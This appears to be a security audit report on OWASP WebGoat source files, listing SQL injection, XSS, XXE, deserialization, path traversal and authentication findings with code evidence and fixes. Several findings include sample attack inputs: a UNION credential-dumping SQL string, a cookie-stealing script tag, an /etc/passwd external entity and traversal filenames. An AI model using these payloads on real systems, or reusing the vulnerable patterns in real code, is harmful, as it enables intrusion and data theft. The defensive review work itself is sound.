- **Explanation**: The "encryption" is a deterministic, fully reversible transformation (lowercase + static random salt → string reverse → hex → Base64) with no secret key and no integrity/authenticity check. Any party with knowledge of the scheme (public lesson source, or anyone who can obtain one encoded token) can trivially decode and re-encode an arbitrary value, e.g., forge a cookie/token claiming a different identity. This is exploitable for authentication/authorization bypass: a modified or hand-crafted token decodes cleanly and is accepted. It is also tamperable without detection — corrupting the token does not produce a verification failure, it just decodes to different content. This code is explicitly labeled as the lesson's "PoC: weak encoding method" (line 14), so it is intentionally vulnerable, but as written it provides no confidentiality, integrity, or anti-forgery guarantees. In any real deployment it must be replaced with an authenticated construction (e.g., AEAD/JWT with a strong secret).

### [LOW] Uncaught exception from decode on malformed/short input
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java:39`
- **CWE**: CWE-248
- **Evidence**:
```java
    return decoded.substring(0, decoded.length() - SALT.length());
```
- **Explanation**: `decode()` is declared as throwing `IllegalArgumentException`, but if the attacker-supplied input base64/hex-decodes to fewer than 10 bytes (the salt length), `decoded.length() - SALT.length()` goes negative and `substring(0, negative)` throws `StringIndexOutOfBoundsException` — an uncaught runtime exception not covered by the declared signature. If the decode path is reached with user-controlled cookie/header values (the intended path of this lesson), malformed input reliably crashes the processing rather than being handled as a clean, rejected token, risking request-level denial of service/error logging and potential downstream exception-handling flaws. Callers must validate the length before slicing and treat decode failure as an explicit rejection.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java

### [HIGH] SQL injection via unsanitized string concatenation into a query executed against the database
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:54`
- **CWE**: CWE-89
- **Evidence**:
```
String query = "";
try (Connection connection = dataSource.getConnection()) {
  boolean usedUnion = this.unionQueryChecker(accountName);
  query = "SELECT * FROM user_data WHERE last_name = '" + accountName + "'";

  return executeSqlInjection(connection, query, usedUnion);
}
```
and in `executeSqlInjection`:
```
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: This is a deliberate/by-design flaw in the WebGoat training lesson — the entire purpose of this assignment is to demonstrate string-concatenated SQL injection (the lesson even documents the expected solution `Smith' union select userid,user_name, password,cookie,cookie, cookie,userid from user_system_data --`). An attacker who can reach `/SqlInjectionAdvanced/attack6a` can submit an `userid_6a` value containing `' UNION SELECT ...` and read the `user_data` / `user_system_data` tables (the lesson's own success criteria check for `dave` and `passW0rD`, i.e., credential material). Note that `unionQueryChecker` (line 65) is only used to choose the feedback message ("appending a new SQL Statement?" vs "using a UNION?") and is not an access control or sanitization — it neither blocks nor restricts the query, so it is trivially irrelevant to the injection.

This is **not** a defect to fix in this codebase — WebGoat intentionally ships vulnerable lessons for training. It is reported here solely because the code as written is a real, exploitable SQL injection if the same pattern were copied into a non-training application; a production implementation must use parameterized queries (`PreparedStatement`) instead of concatenating `accountName` into the query string.

No other exploitable weaknesses were found. The raw user input and query are echoed back in `.output(...)` (lines 59, 77, 90, 105, 112), but rendering escape behavior is outside this file, so no XSS finding can be made on this evidence alone.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java

Note: the target file is part of OWASP WebGoat, a deliberately insecure training application where this lesson is designed to demonstrate SQL injection. That said, the code as written does contain the weaknesses below; they matter if this pattern were copied into a real application (which is the usual hazard with training-app code).

### [HIGH] SQL injection via string concatenation in query
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:49`
- **CWE**: CWE-89
- **Evidence**:
```java
String query = "SELECT * FROM access_log WHERE action LIKE '%" + action + "%'";

Statement statement =
    connection.createStatement(
        ResultSet.TYPE_SCROLL_INSENSITIVE, ResultSet.CONCUR_READ_ONLY);
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The user-supplied `action` (`action_string` request parameter) is concatenated directly into a SQL statement and executed via a raw `Statement`, with no parameterization or escaping. A request containing a quote and SQL can alter the query (e.g., bypass the LIKE filter, return `access_log` contents, or, in the lesson's design, damage/delete the table). In a real deployment this is a textbook full SQL-injection flaw, potentially exposing or corrupting arbitrary database data — including credentials, session tokens, or PII in `access_log`. The correct fix is a `PreparedStatement` with bound parameters, e.g. `"... WHERE action LIKE ?"` with `setString(1, "%" + action + "%")`.

### [LOW] Unescaped error message reflected into HTML output
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:80`
- **CWE**: CWE-79
- **Evidence**:
```java
} catch (SQLException e) {
  if (tableExists(connection)) {
    return failed(this)
        .output(
            "<span class='feedback-negative'>"
                + e.getMessage()
                + "</span><br>"
                + output.toString())
        .build();
```
- **Explanation**: The raw `SQLException` message — which frequently echoes the failing SQL text, including the attacker-controlled `action` value — is concatenated into an output string that the lesson page renders as HTML (evidenced by the `<span>` markup in the same code). An attacker can use `action_string` to inject markup that is reflected unescaped into the response, enabling script execution / HTML injection in the rendering context. Output should be HTML-encoded before being placed in the response.

*No other injection/auth/config flaws were found in this file (the `tableExists(...)` query at line 100 uses a fixed SQL string, so it is not injectable).*

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java

### [HIGH] Unsanitized string concatenation into SQL query (SQL injection)

- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:45`
- **CWE**: CWE-89 (Improper Neutralization of Special Elements used in an SQL Command)
- **Evidence**:
```java
  String queryString = "SELECT * From user_data WHERE Login_Count = ? and userid= " + accountName;
```
- **Explanation**: `accountName` (the `userid` `@RequestParam` passed to `injectableQuery`) is concatenated directly into the `PreparedStatement` text. Only `login_count` is safely parameterized (via `setInt` after an `Integer.parseInt`). Because the identifier/value position for `userid` is never bound, an attacker can inject arbitrary SQL through that parameter (e.g., closing the current string/identifier and appending attacker-controlled SQL), potentially bypassing the intended result set and extracting data from `user_data` beyond what the app intends — including all user rows, which is exactly what the lesson's "success" condition (`results.getRow() >= 6`) checks for. This is the lesson's intended, deliberately exploitable flaw.

### [MEDIUM] Reflected XSS via unencoded user input in the response output

- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:55`
- **CWE**: CWE-79 (Improper Neutralization of Input During Web Page Generation)
- **Evidence**:
```java
    return failed(this)
        .output(
            "Could not parse: "
                + login_count
                + " to a number"
                + "<br> Your query was: "
                + queryString.replace("?", login_count))
        .build();
```
- **Explanation**: The `output(...)` strings are rendered as HTML (they contain literal `<br>` markup and HTML table markup from `SqlInjectionLesson5a.writeTable`, and the success path also returns `queryString.replace("?", login_count)` verbatim). Both `login_count` (in the parse-failure path, concatenated into the message alongside the raw query string) and `accountName` (which is embedded verbatim inside `queryString`) are reflected back unencoded. An attacker can supply `userid`/`login_count` containing HTML/JavaScript markup that executes in the victim's browser when the response is rendered.

### [LOW] Database error details disclosed to the client

- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:104`
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```java
      return failed(this)
          .output(
              sqle.getMessage() + "<br> Your query was: " + queryString.replace("?", login_count))
          .build();
```
- **Explanation**: Raw `SQLException` messages (which typically include vendor-specific database error text, schema/table details and stack-ish context) are returned to the caller, aiding further exploitation/enumeration. This is aggravated by the fact the raw query string (including the injected `userid`) is echoed back as well.

Note: this file is part of the WebGoat deliberately vulnerable training application; the injection and reflection flaws are intentional and exploitable by design. Remediation (if used outside the training context) would mean binding `accountName` as a parameter value (`query.setString(2, accountName)` with `?` in the query, or parameterizing the identifier via a safe mechanism), XML/html-escaping all user input reflected into the output, and replacing raw `sqle.getMessage()` with a generic failure message.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java

### [HIGH] SQL Injection via string concatenation in query
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:50`
- **CWE**: CWE-89
- **Evidence**:
```
      String query =
          "SELECT * FROM employees WHERE last_name = '"
              + name
              + "' AND auth_tan = '"
              + auth_tan
              + "'";
```
- **Explanation**: The `name` and `auth_tan` request parameters are concatenated directly into the SQL statement and executed via `Statement.executeQuery(query)` (line 62). An attacker controls both the `last_name` filter and the `auth_tan` confidentiality check, so crafted input (e.g., a value containing `'` which terminates the literal) breaks the WHERE clause. This lets the attacker bypass the `auth_tan` restriction and read confidential employee records (the row count beyond the intended single record is the explicit success criterion), compromising confidentiality of the employees table. Note this is an intentionally vulnerable lesson flow, but as shipped the injection is unauthenticated and reachable via POST `/SqlInjection/attack8`.

### [MEDIUM] Reflected XSS via unescaped exception message output
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:89`
- **CWE**: CWE-79
- **Evidence**:
```
          return failed(this)
              .output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
              .build();
```
- **Explanation**: `e.getMessage()` from the SQL/connection exception is concatenated into the response body without HTML-escaping (same pattern at lines 95-96). SQLException messages for drivers such as SQLite/H2 typically embed the offending statement, which includes the attacker-controlled `name`/`auth_tan` (e.g. syntax-error messages echoing the full query). An attacker can inject HTML/JavaScript into these parameters and have it reflected unescaped to the client when the query fails, executing arbitrary script in the user's browser.

### [MEDIUM] Unescaped HTML rendering of query results (stored/reflected XSS)
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:118`
- **CWE**: CWE-79
- **Evidence**:
```
            table.append("<td>" + results.getString(i) + "</td>");
```
- **Explanation**: Column names (line 110) and cell values (line 118) from the `ResultSet` are appended into an HTML `<table>` string without any escaping. Any HTML/JavaScript stored in employee data (or reflected through the query results) is rendered raw into the attack output, allowing stored/reflected XSS and HTML injection into the lesson's response body.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java

Context note: this file is part of OWASP WebGoat, a deliberately vulnerable training application — the flaws below are intentional lessons, not accidental defects. I have flagged them as requested, without providing an exploit recipe beyond the code already shown.

### [HIGH] SQL injection via unsanitized string concatenation into a dynamically executed statement
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:50`
- **CWE**: CWE-89
- **Evidence**:
```java
  String queryInjection =
      "SELECT * FROM employees WHERE last_name = '"
          + name
          + "' AND auth_tan = '"
          + auth_tan
          + "'";
  ...
  Statement statement = connection.createStatement(TYPE_SCROLL_SENSITIVE, CONCUR_UPDATABLE);
  SqlInjectionLesson8.log(connection, queryInjection);
  statement.execute(queryInjection);
```
- **Explanation**: Both `name` and `auth_tan` are concatenated directly into SQL and run through `Statement.execute()`, which performs a full parse/execution rather than parameter binding. A submitter controlling either parameter can break out of the string literals, changing the query's semantics and execution scope. In this lesson's context the same path is used to rewrite salary data (the success branch commits changes), so a crafted payload alters query integrity for the employees table. This is a textbook SQL injection (CWE-89); in a non-training deployment it would permit data disclosure, mutation, and exfiltration of the `employees` table.

### [LOW] Raw exception message reflected into attacker-visible output
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:87`
- **CWE**: CWE-209 (Null/Error message information exposure) / CWE-79 (potential reflected XSS)
- **Evidence**:
```java
    return failed(this)
        .output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
        .build();
```
- **Explanation**: The raw `SQLException.getMessage()` — which can embed the submitted SQL tokens/payload — is concatenated directly into the feedback `output` that is rendered to the user without encoding. If the frontend renders this output as HTML, an attacker-controlled token inside the SQL error message can be reflected as active markup, enabling reflected XSS and leaking internal error details. This is lower severity than the primary finding but is a concrete output-encoding weakness in the same code path.

_No other vulnerabilities found; other observations (e.g., unclosed ResultSets/Statements in helper methods) are robustness/resource-handling issues, not exploitable flaws, so they are not reported here._

## src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java

Note on scope before the finding: this file is part of OWASP WebGoat, a deliberately vulnerable training application whose lessons exist precisely to demonstrate exploitation techniques. The weakness below is therefore **intentional by design** rather than an accidental defect — the right fix is to not embed this code in any real/production service, not to patch or reuse it. I can only report it as a finding, not "remediate" it without defeating the lesson.

### [CRITICAL] Unrestricted XStream deserialization of untrusted input
- **File**: `src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java:42`
- **CWE**: CWE-502
- **Evidence**:
```java
  @PostMapping("/VulnerableComponents/attack1")
  public @ResponseBody AttackResult completed(@RequestParam String payload) {
    XStream xstream = new XStream();
    xstream.setClassLoader(Contact.class.getClassLoader());
    xstream.alias("contact", ContactImpl.class);
    xstream.ignoreUnknownElements();
    ...
        if (!StringUtils.isEmpty(payload)) {
          payload =
              payload
                  .replace("+", "")
                  .replace("\r", "")
                  .replace("\n", "")
                  .replace("> ", ">")
                  .replace(" <", "<");
        }
        contact = (Contact) xstream.fromXML(payload);
```
- **Explanation**: The `payload` request parameter is attacker-controlled and is fed straight into `xstream.fromXML(...)` with no allowed-class whitelist/blacklist. The `.replace(...)` cleanup is trivially bypassable and does not restrict which classes can be instantiated or what the XML structure may contain. Against a vulnerable XStream release (the code itself references the CVE-2013-7285 class of issue), a crafted XML document can instantiate arbitrary classes on the application classpath and chain them into code execution on the server host — the `alias`/`ignoreUnknownElements()` setup does not constrain this. This is unauthenticated, because the endpoint performs no access checks. In an actual production context this is a remote-code-execution-class flaw; in WebGoat it is the intentional payload being demonstrated to learners. I deliberately do not provide a working exploit payload here. A secondary observation (not a separate finding) is that raw `ex.getMessage()` is returned in `output(...)`, which echoes internal/exception details to the caller — on a real endpoint that is information disclosure on top of the deserialization flaw.

No other concrete vulnerabilities were found in this file.

## src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java

### [HIGH] Reflected XSS via unsanitized `field1` reflection into rendered output
- **File**: `src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java:65`
- **CWE**: CWE-79
- **Evidence**:
```
      StringBuilder cart = new StringBuilder();
      cart.append("Thank you for shopping at WebGoat. <br />Your support is appreciated<hr />");
      cart.append("<p>We have charged credit card:" + field1 + "<br />");
      cart.append("                             ------------------- <br />");
      cart.append("                               $" + totalSale);
```
- **Explanation**: `field1` (attacker-controlled `@RequestParam`) is concatenated into the `cart` HTML and returned via `.output(cart.toString())` (lines 79, 84, 89) with no output encoding or sanitization. Any consumer that renders the output HTML/JavaScript context (e.g., a page/email rendering the cart) executes attacker-supplied markup — e.g., a payload such as `<script>alert(document.cookie)</script>` or an event-handler tag in `field1` runs in the victim's session. Note that this file is part of OWASP WebGoat, a deliberately vulnerable training application whose lesson is to demonstrate reflected XSS, so the reflection is the designed purpose of the lesson rather than an accidental flaw; it is not guarded against the way a production endpoint would be (no `htmlEncode`/`text` context output, no CSP/Trusted Types). Any real (non-training) reuse of this code path would be directly exploitable for XSS, session theft, or arbitrary actions in the victim's origin.

**Bypass note (the weak gate):** the `XSS_PATTERN` in `field2` (line 52) and the success check in `field1` (line 74) are regex-based checks that match only a literal `<script>` tag with no attributes and a mandatory `</script>`; they do not establish that any output is safe. They only choose success/failure messaging, not safety.

## src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java

### [MEDIUM] Path traversal via unsanitized username in secret-file path
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java:56`
- **CWE**: CWE-22
- **Evidence**:
```
      File targetDirectory = new File(webGoatHomeDirectory, "/XXE/" + user.getUsername());
```
- **Explanation**: `user.getUsername()` is concatenated directly into a filesystem path (the leading slash is stripped by the `File(parent, child)` constructor). A username containing `..` segments resolves outside `webGoatHomeDirectory`, and `mkdirs()` plus `Files.writeString(...)` (line 61) then create directories and write `secret.txt` outside the intended sandbox. An attacker who controls the account username (e.g. via registration/account-creation flows) can escape the `XXE/` subdirectory and place files in attacker-chosen, writable locations as the application user, or collide with/overwrite existing `secret.txt` files. Normalizing/validating the username (e.g. rejecting `/`, `\`, `..`, leading dots) before path construction is required.

### [LOW] Default empty secret string makes the success check always pass
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java:74`
- **CWE**: CWE-835
- **Evidence**:
```
      var fileContentsForUser = userToFileContents.getOrDefault(user, "");

      // Solution is posted by the user as a separate comment
      if (commentStr.contains(fileContentsForUser)) {
```
- **Explanation**: When the map has no entry for the user (e.g. request arrives before `initialize()` populates it, or after a restart — the map is in-memory and never persisted), `fileContentsForUser` defaults to `""`, and `String.contains("")` is always `true`. Any submitted comment body then reports success without any correct solution being supplied, defeating the lesson/assignment's failure detection. The empty-default should be rejected explicitly (fail closed) instead of falling back to an empty string.

## src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java

### [HIGH] XML external entity (XXE) parsing of attacker-controlled XML when hardening is disabled
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java:74`
- **CWE**: CWE-611
- **Evidence**:
```
  protected Comment parseXml(String xml, boolean securityEnabled)
      throws XMLStreamException, JAXBException {
    var jc = JAXBContext.newInstance(Comment.class);
    var xif = XMLInputFactory.newInstance();

    // TODO fix me disabled for now.
    if (securityEnabled) {
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_DTD, ""); // Compliant
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_SCHEMA, ""); // compliant
    }

    var xsr = xif.createXMLStreamReader(new StringReader(xml));
```
- **Explanation**: The caller-supplied `xml` string is parsed directly into a `Comment` without any restriction when `securityEnabled` is false. On platforms where external entity/DTD processing is not disabled by default (or where the JAXB/unmarshaller path still honors external entities), an attacker who can submit the XML can supply a document with a DOCTYPE and an external general entity to read local files (e.g., `file:///etc/passwd`) or to perform external-resource access. Only the two `ACCESS_EXTERNAL_*` properties are disabled, which is not a complete hardening posture (e.g., no `FEATURE_SECURE_PROCESSING`, and no restriction on entities in general). Note this file is WebGoat's XXE lesson and the insecure path appears to be the deliberate demonstration; if this code is used outside the training context, it is insecure as shipped. Consumers must pass `securityEnabled=true`, and the lesson should be treated as a fix-me example, not production code.

### [LOW] Broken private-comment storage keyed inconsistently (user data loss)
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java:91`
- **CWE**: CWE-754
- **Evidence**:
```
      var comments = userComments.getOrDefault(user.getUsername(), new Comments());
      comments.add(comment);
      userComments.put(user, comments);
```
- **Explanation**: `userComments` is declared as `Map<WebGoatUser, Comments>` and is read/written elsewhere with the `WebGoatUser` key (`userComments.get(user)` in `getComments()`, `userComments.remove(user)` in `reset()`, and `put(user, comments)` here). But this lookup uses `user.getUsername()` — a `String` key — which can never match the `WebGoatUser` keys. Every call therefore starts from a fresh empty `Comments`, adds the new comment, and `put(user, comments)` overwrites the user's existing private-comment entry, silently discarding all previously stored private comments for that user. A user's own private (non-visible) comments are lost on each subsequent post. No cross-user leak is introduced (`getComments(user)` is strictly scoped to the calling user), but the privacy/data-integrity intent of the private-comment mechanism is broken; the key should be the same object (e.g., `getOrDefault(user, ...)`).

## src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java

### [HIGH] XML parser invoked on attacker-controlled input in non-safe mode
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:60`
- **CWE**: CWE-611
- **Evidence**:
```
if (null != contentType && contentType.contains(MediaType.APPLICATION_XML_VALUE)) {
  try {
    Comment comment = comments.parseXml(commentStr, false);
    comments.addComment(comment, user, false);
```
- **Explanation**: The request body (`commentStr`) is untrusted attacker input taken directly from the request and passed to an XML parser as the second argument `false` (non-safe mode). Combined with the lesson package (`org.owasp.webgoat.lessons.xxe`) and the surrounding assignment flow (comment text is expected to contain directory names from `/etc` etc., which only happens after an external entity resolves the local file), an attacker can submit an XML payload containing a DTD with an external entity pointing at a local file (e.g., `file:///etc/passwd`), and the parsed comment text will carry the file contents. This is the classic XXE pattern: exfiltration/read of arbitrary files and, depending on the parser and server configuration, further impact such as SSRF or DoS. Note the actual parser lives in the unseen `CommentsCache` class; if it honors the `false` flag by disabling secure processing and DTD restrictions, the finding is fully exploitable — the lesson's whole purpose is to demonstrate exactly that. If the parser were hardened defensively, the whole lesson would fail, so the non-safe mode is by design here (WebGoat is an intentionally vulnerable training app).

### [LOW] Internal stack trace disclosed to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:66`
- **CWE**: CWE-209
- **Evidence**:
```
} catch (Exception e) {
  String error = ExceptionUtils.getStackTrace(e);
  attackResult = failed(this).feedback("xxe.content.type.feedback.xml").output(error).build();
}
```
- **Explanation**: When XML parsing fails, the full Java stack trace (class names, file paths, internal exception messages) of the exception is placed into the assignment output returned to the caller. This leaks internal application structure and exception details that help an attacker understand the parsing path and craft more targeted payloads. The exception message/stack should never be returned verbatim to the client; a generic error plus a server-side log entry is the correct handling.

Note: the JSON branch (`APPLICATION_JSON_VALUE.equals(contentType)`) uses an exact-match content-type check while the XML branch uses `contentType.contains(MediaType.APPLICATION_XML_VALUE)`; as written there is no bypass-related security impact beyond what is described above, so no separate finding is reported for it.

## src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java

### [HIGH] Arbitrary XML external entity injection (XXE) via user-controlled request body

- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:54`
- **CWE**: CWE-611
- **Evidence**:
```
  var comment = comments.parseXml(commentStr, false);
```
where `commentStr` is the raw untrusted `@RequestBody String`:
```
  public AttackResult createNewComment(
      @RequestBody String commentStr, @CurrentUser WebGoatUser user) {
```
- **Explanation**: The endpoint accepts an arbitrary, unsanitized XML document from the client and passes it to `CommentsCache.parseXml(...)` with the second argument set to `false`, i.e. in a non-secure mode (external-entity processing not disabled). An attacker who can reach `POST /xxe/simple` can supply an XML payload containing a `DOCTYPE` with external/SYSTEM entities (e.g. `<!ENTITY x SYSTEM "file:/etc/passwd">` or an `http://`/`ftp:` SYSTEM URL). Depending on the parser's configuration, this enables local file disclosure and outbound requests (SSRF); the parsed `comment` is then stored/returned, giving the attacker a read channel. This is a classic XXE with file-read / SSRF impact.

### [LOW] Stack traces returned to the client

- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:60`
- **CWE**: CWE-215
- **Evidence**:
```
      } catch (Exception e) {
        error = ExceptionUtils.getStackTrace(e);
      }
      return failed(this).output(error).build();
```
- **Explanation**: Any exception thrown during parsing/processing is captured and its full stack trace (exception class, packages, line numbers, internal class names) is returned verbatim to the caller as the assignment output. In a real deployment this exposes internal code paths and environment details that help an attacker craft further attack steps. (Low in the training-app context, but still a concrete information-disclosure weakness.)

Note: this is the WebGoat training codebase, so the XXE is an intentional lesson rather than an accidental defect — the findings above describe the weaknesses as present in the code; they should not be deployed as-is outside the isolated lesson environment.

## src/main/java/org/owasp/webgoat/webwolf/FileServer.java

### [HIGH] Arbitrary file write / path traversal via unsanitized multipart filename
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:91`
- **CWE**: CWE-22 (Path Traversal), CWE-73 (External Control of File Name/Path)
- **Evidence**:
```java
var destinationDir = new File(fileLocation, username);
destinationDir.mkdirs();
// ...
try (InputStream is = multipartFile.getInputStream()) {
  var destinationFile = destinationDir.toPath().resolve(multipartFile.getOriginalFilename());
  Files.deleteIfExists(destinationFile);
  Files.copy(is, destinationFile);
}
```
- **Explanation**: `MultipartFile.getOriginalFilename()` is used verbatim as the target path component. Spring does not sanitize it, so an attacker (with any authenticated session capable of posting to `/fileupload`) can set the filename to an absolute path or a `../` traversal sequence, e.g. `filename="../../../WEB-INF/web.xml"` or `filename="/etc/cron.d/x"`. `Path.resolve()` will honor absolute paths and resolve `..` segments, so `Files.copy()` writes attacker-controlled content to arbitrary locations writable by the application account (e.g. application code/config, shell scripts, or other user files). Additionally, `Files.deleteIfExists(destinationFile)` deletes whatever file the unsanitized path resolves to, enabling deletion of arbitrary files. This is both an arbitrary-file-write and arbitrary-file-delete primitive.

### [LOW] Absolute server filesystem path disclosure via unauthenticated endpoint
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:68`
- **CWE**: CWE-200 (Exposure of Sensitive Information)
- **Evidence**:
```java
@RequestMapping(
    path = "/file-server-location",
    consumes = ALL_VALUE,
    produces = MediaType.TEXT_PLAIN_VALUE)
@ResponseBody
public String getFileLocation() {
  return fileLocation;
}
```
- **Explanation**: The endpoint returns the configured `webwolf.fileserver.location` — the absolute server-side filesystem path of the upload directory — to any client (it is `@ResponseBody` with no authentication requirement visible). This leaks internal directory structure/layout to remote clients, aiding reconnaissance and tailoring attacks against the deployment.

## src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java

### [MEDIUM] Unauthenticated static file exposure of the configured directory via `/files/**` resource handler
- **File**: `src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java:25`
- **CWE**: CWE-200 (Information Exposure)
- **Evidence**:
```
registry.addResourceHandler("/files/**").addResourceLocations("file:///" + fileLocation + "/");
```
- **Explanation**: This handler maps the entire configured `webwolf.fileserver.location` directory to the public `/files/**` URL with no path pattern, content-type restriction, or explicit access control in this file. Any file placed in that directory (including user-uploaded files and any sensitive files accidentally placed there) is retrievable over HTTP simply by requesting `/files/<name>`. The only control is the `UserInterceptor` added with no path patterns, and whether it actually enforces authentication on `/files/**` cannot be verified from this file — the path is registered before any per-path access-control decision, so the handler exposes whoever can reach it. An attacker can enumerate and download the directory contents, disclosing sensitive data (e.g., uploaded credentials, logs, or other tenants' uploads) that should not be publicly served. This is accentuated because the location is concatenated into the `file:///` URI directly, so any misconfiguration of the property (e.g., pointing it at a broad or sensitive directory) widens the exposure with no validation (`createDirectory()` also silently `mkdirs()` the property value at startup, without checking it is a dedicated, safe directory). Recommendation: restrict the handler to a dedicated uploads directory, add explicit path-pattern access control / exclude it from anonymous access, and validate/fail fast on `${webwolf.fileserver.location}` at startup. Note: this repository is an intentionally-vulnerable training application (OWASP WebGoat), so the exposure of the lab's file server is partly by design — the finding above applies to the hardened/production use of this configuration.

_No other vulnerabilities found in this file (e.g., Spring's resource handler rejects `..` traversal, and the `UserInterceptor` path configuration cannot be evaluated here)._

## src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java

### [HIGH] CSRF protection completely disabled
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:47`
- **CWE**: CWE-352
- **Evidence**:
```java
          .csrf(csrf -> csrf.disable())
```
- **Explanation**: Disabling CSRF protection means every state-changing request (including the unauthenticated POST endpoints under `/files` and `/requests`) can be issued by a victim's browser without a token check. Any form post or state-changing action that relies on session cookies (e.g., after a user logs in via the app's session) can be triggered by a cross-site page, allowing forced uploads/requests or other authenticated actions to be performed without the user's consent.

### [HIGH] Passwords stored/compared in plaintext
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:85`
- **CWE**: CWE-256
- **Evidence**:
```java
  @Bean
  public NoOpPasswordEncoder passwordEncoder() {
    return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
  }
```
- **Explanation**: Registering a `NoOpPasswordEncoder` means passwords are stored and compared as raw plaintext. Credential compromise (database dump, log leak, backup exposure) immediately yields usable passwords, and any stored credential is readable by anyone with access to the backing store — the exact opposite of proper password storage.

### [HIGH] Unauthenticated file/request endpoints callable by anyone
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:44`
- **CWE**: CWE-306
- **Evidence**:
```java
                auth.requestMatchers(HttpMethod.POST, "/files", "/requests").permitAll();
```
- **Explanation**: POST requests to `/files` and `/requests` are explicitly permitted without authentication. Since no login is required, an unauthenticated attacker can directly invoke these endpoints — including the file upload flow — enabling arbitrary file creation/uploads or request processing outside any intended access boundary.

### [MEDIUM] Unauthenticated read access to `/files/**`
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:37`
- **CWE**: CWE-284
- **Evidence**:
```java
                auth.requestMatchers(
                        HttpMethod.GET,
                        "/fileupload/**",
                        "/files/**",
                        "/landing/**",
                        "/PasswordReset/**")
                    .permitAll();
```
- **Explanation**: Any anonymous client can `GET` anything under `/files/**` (and the upload/reset areas) without a session. If the files endpoint exposes uploaded content, user data, or other private artifacts, the absence of an authentication requirement makes that data readable by unauthenticated attackers.

## src/main/java/org/owasp/webgoat/webwolf/user/UserService.java

### [MEDIUM] Plaintext password passed to persistence layer without any encoding in the service
- **File**: `src/main/java/org/owasp/webgoat/webwolf/user/UserService.java:31`
- **CWE**: CWE-312 (Cleartext Storage of Sensitive Information)
- **Evidence**:
```
  public void addUser(final String username, final String password) {
    userRepository.save(new WebWolfUser(username, password));
  }
```
- **Explanation**: `addUser` accepts the raw password and persists it to `userRepository` with no hashing, encoding, or validation in this class. Whatever hashing, if any, is applied, happens inside `WebWolfUser`/the repository, which is outside the scope of this file — so the service is the point at which the secret enters storage and provides no guarantee that it is protected. Any caller of this method (e.g., an unauthenticated/registration/test endpoint that invokes it) can cause plaintext or weakly-protected credentials to be written to the datastore, and any reader of that store (DB dump, query, backup, log via exceptions in `loadUserByUsername` if it ever reflected state) gains usable passwords. Fix it at this layer: require a pre-encoded password or perform encoding (e.g., via a Spring `PasswordEncoder` with a strong adaptive algorithm such as BCrypt/Argon2) before the user object is created and saved, and validate/reject missing or trivially weak passwords here. **Note**: whether the password is stored in plaintext depends on `WebWolfUser`, which is not shown; if `WebWolfUser` already applies a proper encoding in its constructor and `createUser()` properly uses an encoder-aware `UserDetails`, this finding downgrades to a design note rather than an exploitable flaw — it should be verified against that class before being treated as a confirmed exploitable bug.

